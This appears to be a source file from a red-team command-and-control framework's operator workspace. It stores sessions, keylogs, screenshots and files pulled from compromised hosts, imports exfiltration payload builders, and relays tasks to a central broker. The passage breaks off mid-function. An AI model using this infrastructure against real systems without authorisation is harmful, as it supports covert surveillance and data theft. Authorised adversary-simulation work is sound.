#!/usr/bin/env python3
"""Per-operator workspace service for Minimal-RMM.

Run this service inside an Exegol container. It serves the existing WebUI on
loopback, persists transcripts and artifacts in a local SQLite database, and
relays operator actions and pivot task batches to the central RMM broker over
authenticated HTTP.
"""

from __future__ import annotations

from rmm_settings import SettingsError, active_store, bootstrap, record_flags, settings_api, getenv as settings_getenv

if __name__ == "__main__":
    bootstrap("workspace")

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import argparse
import base64
from functools import wraps
import hashlib
import hmac
import http.client
import json
import os
from pathlib import Path
import re
import shutil
import signal
import socket
import sqlite3
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone
from typing import Any

from rmm_rclone import (
    RcloneConfigError,
    build_exfil_payload,
    build_plugin_exfil_job,
    get_rclone_default_profile,
    load_profiles,
    validate_profiles,
    rclone_public_config,
)
from rmm_ai_skills import list_ai_skills, resolve_ai_skills
from rmm_asset_store import AssetError, AssetStore, decode_asset_content
from rmm_embeddings import EmbeddingStore, embedding_api
from rmm_bloodhound import bloodhound_api
from rmm_bloodhound_broker import execute_workspace_request
from rmm_plugin_releases import PluginRuntimeSyncError, plugin_release_api
from rmm_plugin_sources import plugin_sources_api
from rmm_ui_state import UiStateError, normalize_ui_state
from workspace_pivot import WorkspacePivotManager


ROOT = Path(__file__).resolve().parent
WEB_DIR = ROOT / "web"
DEFAULT_BIND = "127.0.0.1"
DEFAULT_PORT = 8787
DEFAULT_DATA_DIR = Path(settings_getenv("RMM_WORKSPACE_DATA", "~/.minimal-rmm")).expanduser()
MAX_LOCAL_BODY = int(settings_getenv("RMM_WORKSPACE_MAX_BODY", str(32 * 1024 * 1024)))
SAFE_NAME_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._ -]{0,199}$")


def _safe_name(value: str, default: str = "artifact") -> str:
    """Reduce an agent supplied basename to a safe local artifact name."""
    name = os.path.basename(str(value or "").replace("\\", "/")).strip().strip(".")
    if not name or name in {".", ".."} or ".." in name:
        return default
    cleaned = "".join(char for char in name if char.isalnum() or char in "._- ")
    cleaned = cleaned.strip()[:200]
    return cleaned if SAFE_NAME_RE.fullmatch(cleaned) else default


def _safe_path(base: Path, name: str) -> Path:
    """Join a basename under a local workspace directory."""
    root = base.resolve()
    path = (root / name).resolve()
    if path != root and root not in path.parents:
        raise ValueError("artifact path escapes workspace storage")
    return path


def _session_prefix(session_id: str) -> str:
    """Return the stable twelve-character artifact prefix for a session."""
    return hashlib.sha256(str(session_id).encode("utf-8")).hexdigest()[:12]


def _artifact_received_at(value, path):
    """Return an absolute receipt time, using file mtime for legacy naive values."""
    try:
        parsed = datetime.fromisoformat(value) if value else None
        if parsed is not None and parsed.tzinfo is not None:
            return parsed.astimezone(timezone.utc).isoformat()
    except (ValueError, TypeError):
        pass
    try:
        return datetime.fromtimestamp(path.stat().st_mtime, timezone.utc).isoformat()
    except OSError:
        return None


class WorkspaceStore:
    """SQLite-backed workspace-local sessions, events, chats, and artifacts."""

    def __init__(self, data_dir: str | os.PathLike[str], workspace_id: str):
        self.data_dir = Path(data_dir).expanduser().resolve()
        self.workspace_id = workspace_id
        self.data_dir.mkdir(parents=True, exist_ok=True)
        try:
            os.chmod(self.data_dir, 0o700)
        except OSError:
            pass
        self.artifact_dir = self.data_dir / "artifacts"
        self.download_dir = self.artifact_dir / "downloads"
        self.screenshot_dir = self.artifact_dir / "screenshots"
        self.keylog_dir = self.artifact_dir / "keylogs"
        self.parts_dir = self.data_dir / "parts"
        for path in (self.download_dir, self.screenshot_dir, self.keylog_dir, self.parts_dir):
            path.mkdir(parents=True, exist_ok=True)
            try:
                os.chmod(path, 0o700)
            except OSError:
                pass
        self.assets = AssetStore(self.data_dir / "assets")
        self._lock = threading.RLock()
        self._progress = {}
        self._db = sqlite3.connect(self.data_dir / "workspace.db", check_same_thread=False)
        self._db.row_factory = sqlite3.Row
        self._db.execute("PRAGMA journal_mode=WAL")
        self._db.execute("PRAGMA foreign_keys=ON")
        self._init_schema()
        self.embeddings = EmbeddingStore(self.data_dir / "workspace.db")
        try:
            os.chmod(self.data_dir / "workspace.db", 0o600)
        except OSError:
            pass

    @property
    def asset_store(self) -> AssetStore:
        """Return the persistent workspace asset store."""
        return self.assets

    def asset_list(self, kind: str | None = None) -> list[dict[str, Any]]:
        """List operator-managed assets stored in this workspace."""
        return self.assets.list(kind)

    def get_ui_state(self) -> dict[str, dict[str, str]] | None:
        """Load the persisted workspace WebUI state from the local database."""
        with self._lock:
            row = self._db.execute(
                "SELECT payload FROM ui_state WHERE namespace='workspace'"
            ).fetchone()
        if not row:
            return None
        try:
            payload = json.loads(row["payload"])
        except (TypeError, json.JSONDecodeError) as exc:
            raise UiStateError("stored UI state is invalid") from exc
        return normalize_ui_state(payload)

    def set_ui_state(self, payload: dict[str, Any]) -> dict[str, Any]:
        """Normalize and persist workspace WebUI state in SQLite."""
        normalized = normalize_ui_state(payload)
        encoded = json.dumps(normalized, ensure_ascii=False, separators=(",", ":"))
        updated_at = datetime.now().isoformat(timespec="seconds")
        with self._lock:
            self._db.execute(
                "INSERT INTO ui_state(namespace,payload,updated_at) VALUES('workspace',?,?) "
                "ON CONFLICT(namespace) DO UPDATE SET payload=excluded.payload,updated_at=excluded.updated_at",
                (encoded, updated_at),
            )
            self._db.commit()
        return {"state": normalized, "updated_at": updated_at}

    def rclone_profiles(self) -> dict[str, dict]:
        """Read registered, enabled owner-local profile assets; loose files never activate."""
        profiles: dict[str, dict] = {}
        try:
            for row in self.assets.list('rclone', include_disabled=False):
                payload = json.loads(self.assets.read('rclone', row['name']))
                loaded = validate_profiles(payload, Path(row['name']).stem)
                if profiles.keys() & loaded.keys():
                    raise RcloneConfigError('Duplicate rclone profile names; consolidate workspace profile files')
                profiles.update(loaded)
        except (AssetError, OSError, UnicodeError, json.JSONDecodeError):
            raise RcloneConfigError('Cannot read managed workspace rclone profiles; check uploaded assets and asset inventory') from None
        return profiles

    def skill_directories(self) -> list[str]:
        """Return built-in skills followed by the workspace skill overlay."""
        builtin = str(ROOT / "ai-skills")
        custom = settings_getenv("RMM_AI_SKILLS_DIR", "").strip()
        return [builtin, *([custom] if custom else []), str(self.assets.root / "skills")]

    def skill_overrides(self) -> dict[str, bool]:
        """Return explicit workspace skill enablement flags."""
        flags = self.assets.flags("skills")
        for name, enabled in list(flags.items()):
            if name.lower().endswith(".md"):
                flags.setdefault(Path(name).stem.lower(), enabled)
        return flags

    def list_skills(self) -> list[dict]:
        """Return built-in and uploaded skill metadata with workspace state."""
        return list_ai_skills(self.skill_directories(), self.skill_overrides())

    def selected_skill_documents(self, skill_ids: list[str] | None) -> list[dict]:
        """Return selected local skill documents for forwarding to the central AI loop."""
        return resolve_ai_skills(skill_ids, self.skill_directories(), self.skill_overrides())

    def _init_schema(self) -> None:
        """Create the local workspace schema on first start."""
        with self._lock:
            self._db.executescript(
                """
                CREATE TABLE IF NOT EXISTS metadata (
                    key TEXT PRIMARY KEY,
                    value TEXT NOT NULL
                );
                CREATE TABLE IF NOT EXISTS ui_state (
                    namespace TEXT PRIMARY KEY,
                    payload TEXT NOT NULL,
                    updated_at TEXT NOT NULL
                );
                CREATE TABLE IF NOT EXISTS sessions (
                    session_id TEXT PRIMARY KEY,
                    payload TEXT NOT NULL,
                    active INTEGER NOT NULL DEFAULT 1,
                    updated_at TEXT NOT NULL,
                    ended_at TEXT
                );
                CREATE TABLE IF NOT EXISTS events (
                    session_id TEXT NOT NULL,
                    event_id INTEGER NOT NULL,
                    payload TEXT NOT NULL,
                    PRIMARY KEY (session_id, event_id)
                );
                CREATE TABLE IF NOT EXISTS session_kills (
                    session_id TEXT PRIMARY KEY,
                    killed_at TEXT NOT NULL
                );
                CREATE TABLE IF NOT EXISTS downloads (
                    artifact TEXT PRIMARY KEY,
                    session_id TEXT NOT NULL,
                    remote_path TEXT NOT NULL,
                    size INTEGER NOT NULL,
                    received_at TEXT NOT NULL
                );
                CREATE TABLE IF NOT EXISTS event_receipts (
                    epoch TEXT NOT NULL,
                    cursor INTEGER NOT NULL,
                    PRIMARY KEY (epoch, cursor)
                );
                CREATE TABLE IF NOT EXISTS ai_chats (
                    session_id TEXT PRIMARY KEY,
                    payload TEXT NOT NULL
                );
                """
            )
            self._db.commit()

    def close(self) -> None:
        """Close the local SQLite connection."""
        with self._lock:
            self.embeddings.close()
            self._db.close()

    def get_cursor(self) -> int:
        """Return the last central workspace event cursor applied locally."""
        with self._lock:
            row = self._db.execute("SELECT value FROM metadata WHERE key='event_cursor'").fetchone()
        try:
            return max(0, int(row[0])) if row else 0
        except (TypeError, ValueError):
            return 0

    def set_cursor(self, cursor: int) -> None:
        """Persist the central workspace event cursor atomically."""
        with self._lock:
            self._db.execute(
                "INSERT INTO metadata(key,value) VALUES('event_cursor',?) "
                "ON CONFLICT(key) DO UPDATE SET value=excluded.value",
                (str(max(0, int(cursor))),),
            )
            self._db.commit()

    def get_event_epoch(self) -> str:
        """Read the central process identity associated with the durable cursor."""
        with self._lock:
            row = self._db.execute("SELECT value FROM metadata WHERE key='event_epoch'").fetchone()
            return row[0] if row else ''

    def set_event_checkpoint(self, epoch: str, cursor: int) -> None:
        """Persist a stream identity and its cursor together after applying events."""
        with self._lock:
            self._db.executemany("INSERT INTO metadata(key,value) VALUES(?,?) "
                                 "ON CONFLICT(key) DO UPDATE SET value=excluded.value",
                                 [('event_epoch', epoch), ('event_cursor', str(cursor))])
            self._db.commit()

    def apply_stream_event(self, session_id, event, epoch, cursor):
        """Deduplicate stream envelopes while preserving locally monotonic history IDs."""
        if event.get('type') == 'download_progress' and cursor > 0:
            try:
                progress = json.loads(event.get('body', ''))
            except (ValueError, TypeError):
                return
            if not isinstance(progress, dict) or not isinstance(progress.get('remote_path'), str):
                return
            key = (session_id, event['type'], progress['remote_path'])
            with self._lock:
                self._progress.pop(key, None)
                self._progress[key] = (time.monotonic(), dict(event))
                while len(self._progress) > 256:
                    self._progress.pop(next(iter(self._progress)))
            return None
        payload = event.get('workspace_payload')
        data = payload.get('data') if isinstance(payload, dict) and payload.get('kind') == 'file_upload' else None
        # Intermediate chunks have no transcript ID; their stream cursor identifies replays.
        intermediate_chunk = (
            event.get('type') == 'file_upload_chunk'
            and isinstance(data, dict)
            and type(data.get('offset')) is int
            and data['offset'] >= 0
            and data.get('eof') is False
        )
        if (type(event.get('id')) is not int or event['id'] < 0
                or (event['id'] == 0 and not intermediate_chunk) or cursor <= 0):
            raise ValueError('Invalid workspace event envelope')
        with self._lock:
            if self._db.execute('SELECT 1 FROM event_receipts WHERE epoch=? AND cursor=?', (epoch, cursor)).fetchone():
                return None
            last_id = self._db.execute('SELECT COALESCE(MAX(event_id),0) FROM events WHERE session_id=?',
                                       (session_id,)).fetchone()[0]
            local = dict(event, id=last_id + 1, source_event_id=event.get('id'), source_epoch=epoch, source_cursor=cursor)
            try:
                self.apply_event(session_id, local, commit=False)
                self._db.execute('INSERT INTO event_receipts VALUES(?,?)', (epoch, cursor))
                self._db.commit()
            except BaseException:
                self._db.rollback()
                raise
            payload = event.get('workspace_payload')
            data = payload.get('data') if isinstance(payload, dict) and payload.get('kind') == 'file_upload' else None
            if isinstance(data, dict) and 'offset' in data and data.get('eof'):
                # Keep complete staging bytes until the replay receipt is durable.
                self._upload_staging_path(session_id, data).unlink(missing_ok=True)
            return local

    def get_progress(self, session_ref):
        """Read recent live transfer progress without changing transcript cursors."""
        session = self.resolve_session(session_ref)
        if not session:
            return []
        with self._lock:
            cutoff = time.monotonic() - 120
            self._progress = {key: value for key, value in self._progress.items() if value[0] >= cutoff}
            return [dict(value[1]) for key, value in self._progress.items() if key[0] == session['id']]

    def sync_sessions(self, records: list[dict[str, Any]]) -> None:
        """Upsert active central sessions and archive rows absent from a fresh sync."""
        now = datetime.now().isoformat()
        seen: set[str] = set()
        with self._lock:
            killed = {row[0] for row in self._db.execute("SELECT session_id FROM session_kills")}
            for record in records:
                if not isinstance(record, dict) or not record.get("id"):
                    continue
                session_id = str(record["id"])
                if session_id in killed:
                    continue
                seen.add(session_id)
                self._db.execute(
                    "INSERT INTO sessions(session_id,payload,active,updated_at,ended_at) "
                    "VALUES(?,?,1,?,NULL) ON CONFLICT(session_id) DO UPDATE SET "
                    "payload=excluded.payload,active=1,updated_at=excluded.updated_at,ended_at=NULL",
                    (session_id, json.dumps(record, ensure_ascii=False), now),
                )
            if seen:
                placeholders = ",".join("?" for _ in seen)
                self._db.execute(
                    f"UPDATE sessions SET active=0,ended_at=COALESCE(ended_at,?) "
                    f"WHERE active=1 AND session_id NOT IN ({placeholders})",
                    (now, *sorted(seen)),
                )
            else:
                self._db.execute(
                    "UPDATE sessions SET active=0,ended_at=COALESCE(ended_at,?) WHERE active=1",
                    (now,),
                )
            self._db.commit()

    def mark_session_killed(self, session_id: str) -> None:
        """Archive an acknowledged kill and prevent stale snapshots from reviving it."""
        now = datetime.now().isoformat()
        with self._lock:
            row = self._db.execute("SELECT * FROM sessions WHERE session_id=?", (session_id,)).fetchone()
            payload = self._decode_session(row) or {"id": session_id}
            payload.update({"end_reason": "killed"})
            self._db.execute(
                "INSERT OR IGNORE INTO session_kills(session_id,killed_at) VALUES(?,?)",
                (session_id, now),
            )
            self._db.execute(
                "INSERT INTO sessions(session_id,payload,active,updated_at,ended_at) VALUES(?,?,0,?,?) "
                "ON CONFLICT(session_id) DO UPDATE SET payload=excluded.payload,active=0,"
                "updated_at=excluded.updated_at,ended_at=COALESCE(sessions.ended_at,excluded.ended_at)",
                (session_id, json.dumps(payload, ensure_ascii=False), now, now),
            )
            self._db.execute("DELETE FROM ai_chats WHERE session_id=?", (session_id,))
            self._db.commit()

    def is_session_killed(self, session_id: str) -> bool:
        """Check the durable kill marker before restoring session resources."""
        with self._lock:
            return self._db.execute(
                "SELECT 1 FROM session_kills WHERE session_id=?", (session_id,)
            ).fetchone() is not None

    @staticmethod
    def _decode_session(row: sqlite3.Row | None) -> dict[str, Any] | None:
        """Decode one session row into the API representation."""
        if not row:
            return None
        try:
            payload = json.loads(row["payload"])
        except (TypeError, json.JSONDecodeError):
            payload = {"id": row["session_id"]}
        if not isinstance(payload, dict):
            payload = {"id": row["session_id"]}
        return payload

    def list_sessions(self) -> list[dict[str, Any]]:
        """Return active workspace sessions in central order."""
        with self._lock:
            rows = self._db.execute(
                "SELECT payload FROM sessions WHERE active=1 ORDER BY updated_at DESC"
            ).fetchall()
        result = []
        for row in rows:
            try:
                payload = json.loads(row["payload"])
            except (TypeError, json.JSONDecodeError):
                continue
            if isinstance(payload, dict):
                result.append(payload)
        return result

    def resolve_session(self, session_ref: str, active_only: bool = False) -> dict[str, Any] | None:
        """Resolve a full session ID or unique prefix from local state."""
        ref = str(session_ref or "").strip()
        if not ref:
            return None
        with self._lock:
            query = "SELECT * FROM sessions WHERE session_id=?"
            params: tuple[Any, ...] = (ref,)
            if active_only:
                query += " AND active=1"
            row = self._db.execute(query, params).fetchone()
            if row:
                return self._decode_session(row)
            if len(ref) < 4:
                return None
            query = "SELECT * FROM sessions WHERE substr(session_id,1,?)=?"
            params = (len(ref), ref)
            if active_only:
                query += " AND active=1"
            rows = self._db.execute(query, params).fetchall()
        if len(rows) != 1:
            return None
        return self._decode_session(rows[0])

    def apply_event(self, session_id: str, event: dict[str, Any], *, commit=True) -> dict[str, Any] | None:
        """Persist one central event and materialize any workspace artifact payload."""
        if not isinstance(event, dict):
            return None
        payload = event.get("workspace_payload")
        local_event = dict(event)
        local_event.pop("workspace_payload", None)
        local_event["artifact"] = None
        local_event["artifact_url"] = None

        command = str(event.get('command') or '')
        if event.get('type') == 'output' and command.startswith('__DOWNLOAD__ '):
            with self._lock:
                self._progress.pop((session_id, 'download_progress', command[len('__DOWNLOAD__ '):].strip()), None)

        if isinstance(payload, dict):
            kind = payload.get("kind")
            if kind == "file_upload":
                # Stable across interrupted receipt replay, distinct for each received event.
                identity = [session_id, event.get('source_epoch', 'local'),
                            event.get('source_cursor', event.get('id'))]
                payload = dict(payload, _artifact_key=hashlib.sha256(
                    json.dumps(identity).encode()).hexdigest()[:24])
                materialized = self._apply_file_upload(session_id, payload, retain_staging=not commit)
                if materialized is None:
                    return None
                with self._lock:
                    remote = str(payload.get('remote_path') or payload.get('data', {}).get('remote_path') or '')
                    self._progress.pop((session_id, 'download_progress', remote), None)
                local_event["artifact"] = materialized
                local_event["artifact_url"] = f"/api/v1/artifacts/downloads/{urllib.parse.quote(materialized)}"
            elif kind == "screenshot":
                materialized = self._apply_screenshot(session_id, payload)
                if materialized:
                    local_event["artifact"] = materialized
                    local_event["artifact_url"] = f"/api/v1/artifacts/screenshots/{urllib.parse.quote(materialized)}"
            elif kind == "keylog":
                materialized = self._apply_keylog(session_id, payload)
                if materialized:
                    local_event["artifact"] = materialized
                    local_event["artifact_url"] = f"/api/v1/artifacts/keylogs/{urllib.parse.quote(materialized)}"

        try:
            event_id = int(local_event.get("id") or 0)
        except (TypeError, ValueError):
            return None
        if event_id <= 0:
            return None
        with self._lock:
            self._db.execute(
                "INSERT OR IGNORE INTO events(session_id,event_id,payload) VALUES(?,?,?)",
                (session_id, event_id, json.dumps(local_event, ensure_ascii=False)),
            )
            if commit:
                self._db.commit()
        return local_event

    def _upload_staging_path(self, session_id, data):
        """Resolve the session-scoped staging path for a chunked upload."""
        upload_id = re.sub(r"[^A-Za-z0-9_-]", "", str(data.get("upload_id") or "default"))[:64] or "default"
        return _safe_path(self.parts_dir, f"{_session_prefix(session_id)}_{upload_id}.part")

    def _apply_file_upload(self, session_id: str, payload: dict[str, Any], *, retain_staging=False) -> str | None:
        """Write one file upload chunk and return its final local basename."""
        data = payload.get("data")
        if not isinstance(data, dict):
            return None
        raw_name = _safe_name(data.get("filename"), "download")
        remote_path = str(payload.get("remote_path") or data.get("remote_path") or raw_name)
        prefix = _session_prefix(session_id)
        artifact_key = payload.get('_artifact_key') or os.urandom(16).hex()
        raw_name = raw_name[-(200 - len(prefix) - len(artifact_key) - 2):]
        filename = f"{prefix}_{artifact_key}_{raw_name}"
        final_path = _safe_path(self.download_dir, filename)
        content_b64 = str(data.get("content") or "")
        try:
            content = base64.b64decode(content_b64, validate=True)
        except (ValueError, TypeError):
            return None
        if "offset" not in data:
            final_path.write_bytes(content)
            self._index_download(filename, session_id, remote_path, final_path.stat().st_size, commit=not retain_staging)
            return filename

        staging = self._upload_staging_path(session_id, data)
        try:
            offset = max(0, int(data.get("offset", 0)))
        except (TypeError, ValueError):
            return None
        if offset and (not staging.exists() or staging.stat().st_size < offset):
            raise ValueError('Upload chunk is missing its preceding bytes')
        if offset == 0:
            mode = "wb"
        else:
            mode = "r+b"
        with staging.open(mode) as handle:
            if mode == "r+b":
                handle.seek(offset)
            handle.write(content)
            handle.truncate()
            handle.flush()
            os.fsync(handle.fileno())
        if not data.get("eof"):
            return None
        if retain_staging:
            publishing = staging.with_suffix('.publish')
            shutil.copyfile(staging, publishing)
            os.replace(publishing, final_path)
        else:
            os.replace(staging, final_path)
        self._index_download(filename, session_id, remote_path, final_path.stat().st_size, commit=not retain_staging)
        return filename

    def _apply_screenshot(self, session_id: str, payload: dict[str, Any]) -> str | None:
        """Decode a screenshot payload into the workspace screenshot directory."""
        try:
            content = base64.b64decode(str(payload.get("content_b64") or ""), validate=True)
        except (ValueError, TypeError):
            return None
        raw_name = _safe_name(payload.get("filename"), f"{datetime.now():%Y%m%d_%H%M%S}.png")
        prefix = _session_prefix(session_id)
        filename = raw_name if raw_name.startswith(f"{prefix}_") else f"{prefix}_{raw_name}"
        if not filename.lower().endswith(".png"):
            filename += ".png"
        path = _safe_path(self.screenshot_dir, filename)
        path.write_bytes(content)
        return filename

    def _apply_keylog(self, session_id: str, payload: dict[str, Any]) -> str | None:
        """Write one keylog payload into the workspace keylog directory."""
        raw_name = _safe_name(payload.get("filename"), f"{datetime.now():%Y%m%d_%H%M%S}.log")
        prefix = _session_prefix(session_id)
        filename = raw_name if raw_name.startswith(f"{prefix}_") else f"{prefix}_{raw_name}"
        if not filename.lower().endswith(".log"):
            filename += ".log"
        path = _safe_path(self.keylog_dir, filename)
        path.write_text(str(payload.get("content") or ""), encoding="utf-8")
        return filename

    def _index_download(self, filename: str, session_id: str, remote_path: str, size: int, *, commit=True) -> None:
        """Update the local download index after a file reaches EOF."""
        received_at = datetime.now(timezone.utc).isoformat()
        with self._lock:
            self._db.execute(
                "INSERT INTO downloads(artifact,session_id,remote_path,size,received_at) VALUES(?,?,?,?,?) "
                "ON CONFLICT(artifact) DO UPDATE SET remote_path=excluded.remote_path,size=excluded.size,received_at=excluded.received_at",
                (filename, session_id, remote_path, int(size), received_at),
            )
            if commit:
                self._db.commit()

    def get_events(self, session_ref: str, since: int = 0, limit: int = 100, *, forward: bool = True) -> list[dict[str, Any]] | None:
        """Read local transcript events for a live or archived session."""
        session = self.resolve_session(session_ref)
        if not session:
            return None
        sid = str(session["id"])
        with self._lock:
            rows = self._db.execute(
                "SELECT payload FROM events WHERE session_id=? AND event_id>? ORDER BY event_id "
                + ("ASC" if forward else "DESC") + " LIMIT ?",
                (sid, max(0, int(since)), max(1, min(1000, int(limit)))),
            ).fetchall()
        if not forward:
            rows.reverse()
        result = []
        for row in rows:
            try:
                event = json.loads(row["payload"])
            except (TypeError, json.JSONDecodeError):
                continue
            if isinstance(event, dict):
                result.append(event)
        return result

    def list_history(self) -> list[dict[str, Any]]:
        """Return locally archived session metadata."""
        with self._lock:
            rows = self._db.execute(
                "SELECT session_id,payload,active,ended_at,updated_at "
                "FROM sessions WHERE active=0 ORDER BY COALESCE(ended_at,updated_at) DESC"
            ).fetchall()
        result = []
        for row in rows:
            payload = self._decode_session(row) or {"id": row["session_id"]}
            payload.update(
                {
                    "session_id": row["session_id"],
                    "active": False,
                    "ended_at": row["ended_at"],
                    "updated_at": row["updated_at"],
                }
            )
            result.append(payload)
        return result

    def history_meta(self, session_ref: str) -> dict[str, Any] | None:
        """Return a live or archived local session record."""
        session = self.resolve_session(session_ref)
        if not session:
            return None
        with self._lock:
            row = self._db.execute(
                "SELECT active,ended_at,updated_at FROM sessions WHERE session_id=?",
                (session["id"],),
            ).fetchone()
        session = dict(session)
        session.update(
            {
                "session_id": session["id"],
                "active": bool(row["active"]) if row else False,
                "ended_at": row["ended_at"] if row else None,
                "updated_at": row["updated_at"] if row else None,
            }
        )
        return session

    def list_downloads(self, session_ref: str) -> list[dict[str, Any]] | None:
        """Return locally indexed downloaded files for one session."""
        session = self.resolve_session(session_ref)
        if not session:
            return None
        with self._lock:
            rows = self._db.execute(
                "SELECT artifact,remote_path,size,received_at FROM downloads "
                "WHERE session_id=? ORDER BY received_at DESC",
                (session["id"],),
            ).fetchall()
        return sorted([
            {
                "artifact": row["artifact"],
                "remote_path": row["remote_path"],
                "size": row["size"],
                "received_at": _artifact_received_at(row["received_at"], self.download_dir / row['artifact']),
                "artifact_url": f"/api/v1/artifacts/downloads/{urllib.parse.quote(row['artifact'])}",
            }
            for row in rows
        ], key=lambda row: row['received_at'] or '', reverse=True)

    def list_artifacts(self, kind: str) -> list[dict[str, Any]]:
        """List workspace downloads or screenshots with their agent identity."""
        if kind not in {"downloads", "screenshots"}:
            raise ValueError("artifact kind must be downloads or screenshots")

        with self._lock:
            session_rows = self._db.execute(
                "SELECT session_id,payload,active FROM sessions"
            ).fetchall()
            download_rows = self._db.execute(
                "SELECT artifact,remote_path,received_at FROM downloads"
            ).fetchall()
        sessions: dict[str, dict[str, Any]] = {}
        for row in session_rows:
            try:
                payload = json.loads(row["payload"])
            except (TypeError, json.JSONDecodeError):
                payload = {}
            if not isinstance(payload, dict):
                payload = {}
            payload.update({"session_id": row["session_id"], "active": bool(row["active"])})
            sessions[_session_prefix(row["session_id"])] = payload
        downloads = {row["artifact"]: row for row in download_rows}

        directory = self.download_dir if kind == "downloads" else self.screenshot_dir
        try:
            paths = sorted(
                path for path in directory.iterdir()
                if path.is_file() and not path.name.endswith(".part")
            )
        except OSError:
            return []
        rows: list[dict[str, Any]] = []
        for path in paths:
            prefix = path.name.split("_", 1)[0]
            session = sessions.get(prefix, {})
            indexed = downloads.get(path.name) if kind == "downloads" else None
            try:
                stat = path.stat()
                size = stat.st_size
                received_at = datetime.fromtimestamp(stat.st_mtime, timezone.utc).isoformat()
            except OSError:
                size = 0
                received_at = datetime.now(timezone.utc).isoformat()
            session_id = str(session.get("session_id") or "") or None
            hostname = str(session.get("hostname") or "?")
            username = str(session.get("username") or "?")
            rows.append(
                {
                    "kind": kind,
                    "artifact": path.name,
                    "remote_path": str(indexed["remote_path"] or "") if indexed else "",
                    "size": size,
                    "received_at": _artifact_received_at(indexed['received_at'], path) if indexed else received_at,
                    "artifact_url": f"/api/v1/artifacts/{kind}/{urllib.parse.quote(path.name)}",
                    "session_id": session_id,
                    "hostname": hostname,
                    "username": username,
                    "agent_label": f"{username}@{hostname}",
                    "active": bool(session.get("active", False)),
                }
            )
        rows.sort(key=lambda row: row.get("received_at") or "", reverse=True)
        return rows

    def artifact_path(self, kind: str, filename: str) -> Path | None:
        """Resolve a local artifact path for the authenticated workspace API."""
        directories = {
            "downloads": self.download_dir,
            "screenshots": self.screenshot_dir,
            "keylogs": self.keylog_dir,
        }
        directory = directories.get(kind)
        if not directory:
            return None
        safe = _safe_name(urllib.parse.unquote(filename), "")
        if not safe:
            return None
        path = _safe_path(directory, safe)
        return path if path.is_file() else None

    def get_ai_chat(self, session_ref: str) -> tuple[str | None, list[dict[str, Any]] | None]:
        """Load local AI chat messages for a live or archived session."""
        session = self.resolve_session(session_ref)
        if not session:
            return None, None
        with self._lock:
            row = self._db.execute(
                "SELECT payload FROM ai_chats WHERE session_id=?", (session["id"],)
            ).fetchone()
        if not row:
            return session["id"], []
        try:
            messages = json.loads(row["payload"])
        except (TypeError, json.JSONDecodeError):
            messages = []
        return session["id"], messages if isinstance(messages, list) else []

    def save_ai_chat(self, session_ref: str, messages: list[dict[str, Any]]) -> bool:
        """Persist normalized AI chat messages locally."""
        session = self.resolve_session(session_ref)
        if not session or not isinstance(messages, list):
            return False
        normalized = []
        for message in messages[-500:]:
            if not isinstance(message, dict):
                continue
            if message.get("role") not in {"user", "assistant"} or not isinstance(message.get("content"), str):
                continue
            normalized.append({"role": message["role"], "content": message["content"],
                               **({"step_state": message["step_state"]} if isinstance(message.get("step_state"), dict) else {})})
        with self._lock:
            self._db.execute(
                "INSERT INTO ai_chats(session_id,payload) VALUES(?,?) "
                "ON CONFLICT(session_id) DO UPDATE SET payload=excluded.payload",
                (session["id"], json.dumps(normalized, ensure_ascii=False)),
            )
            self._db.commit()
        return True

    def clear_ai_chat(self, session_ref: str) -> bool:
        """Delete local AI chat messages for one session."""
        session = self.resolve_session(session_ref)
        if not session:
            return False
        with self._lock:
            self._db.execute("DELETE FROM ai_chats WHERE session_id=?", (session["id"],))
            self._db.commit()
        return True

    def delete_history(self, session_ref: str) -> tuple[bool, str | None, str | None]:
        """Delete an archived local session and its workspace artifacts."""
        session = self.resolve_session(session_ref)
        if not session:
            return False, None, "history_not_found"
        sid = session["id"]
        with self._lock:
            row = self._db.execute("SELECT active FROM sessions WHERE session_id=?", (sid,)).fetchone()
            if not row:
                return False, None, "history_not_found"
            if row["active"]:
                return False, None, "session_still_active"
            artifact_rows = self._db.execute(
                "SELECT artifact FROM downloads WHERE session_id=?", (sid,)
            ).fetchall()
            self._db.execute("DELETE FROM events WHERE session_id=?", (sid,))
            self._db.execute("DELETE FROM downloads WHERE session_id=?", (sid,))
            self._db.execute("DELETE FROM ai_chats WHERE session_id=?", (sid,))
            self._db.execute("DELETE FROM sessions WHERE session_id=?", (sid,))
            self._db.commit()
        prefix = _session_prefix(sid)
        for directory in (self.download_dir, self.screenshot_dir, self.keylog_dir, self.parts_dir):
            for path in directory.glob(f"{prefix}_*"):
                try:
                    path.unlink()
                except OSError:
                    pass
        for row in artifact_rows:
            path = self.artifact_path("downloads", row["artifact"])
            if path:
                try:
                    path.unlink()
                except OSError:
                    pass
        return True, sid, None

    def clear_history(self) -> tuple[int, list[dict[str, str]]]:
        """Delete all archived local session rows."""
        rows = self.list_history()
        deleted = 0
        errors = []
        for row in rows:
            ok, sid, error = self.delete_history(row.get("session_id") or row.get("id"))
            if ok:
                deleted += 1
            else:
                errors.append({"session_id": sid or row.get("session_id", ""), "error": error or "delete_failed"})
        return deleted, errors


class WorkspaceUpstream:
    """HTTP client for authenticated central workspace broker requests."""

    def __init__(self, base_url: str, workspace_id: str, workspace_token: str):
        self.base_url = base_url.rstrip("/")
        self.workspace_id = workspace_id
        self.workspace_token = workspace_token
        self._stopping = threading.Event()
        self._socket_lock = threading.Lock()
        self._sockets: set[socket.socket] = set()

    def close(self) -> None:
        """Cancel active upstream sockets and refuse further broker requests."""
        self._stopping.set()
        with self._socket_lock:
            connections = list(self._sockets)
        for connection in connections:
            try:
                connection.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            connection.close()

    def request(
        self,
        method: str,
        path: str,
        body: dict[str, Any] | None = None,
        timeout: float = 30,
        admin_token: str = "",
    ) -> tuple[int, Any, str]:
        """Send one JSON or binary request to the central broker."""
        if self._stopping.is_set():
            return 0, {"error": "workspace_stopping"}, "application/json"
        owned_sockets = []
        owner = self

        def connection_factory(connection_type):
            """Track the socket before HTTP response headers can block."""
            class TrackedConnection(connection_type):
                def connect(connection_self):
                    super().connect()
                    connection = connection_self.sock
                    with owner._socket_lock:
                        if owner._stopping.is_set():
                            connection.close()
                            raise OSError("workspace is stopping")
                        owner._sockets.add(connection)
                        owned_sockets.append(connection)
                    connection.settimeout(timeout)
            return TrackedConnection

        class HttpHandler(urllib.request.HTTPHandler):
            def http_open(handler_self, request):
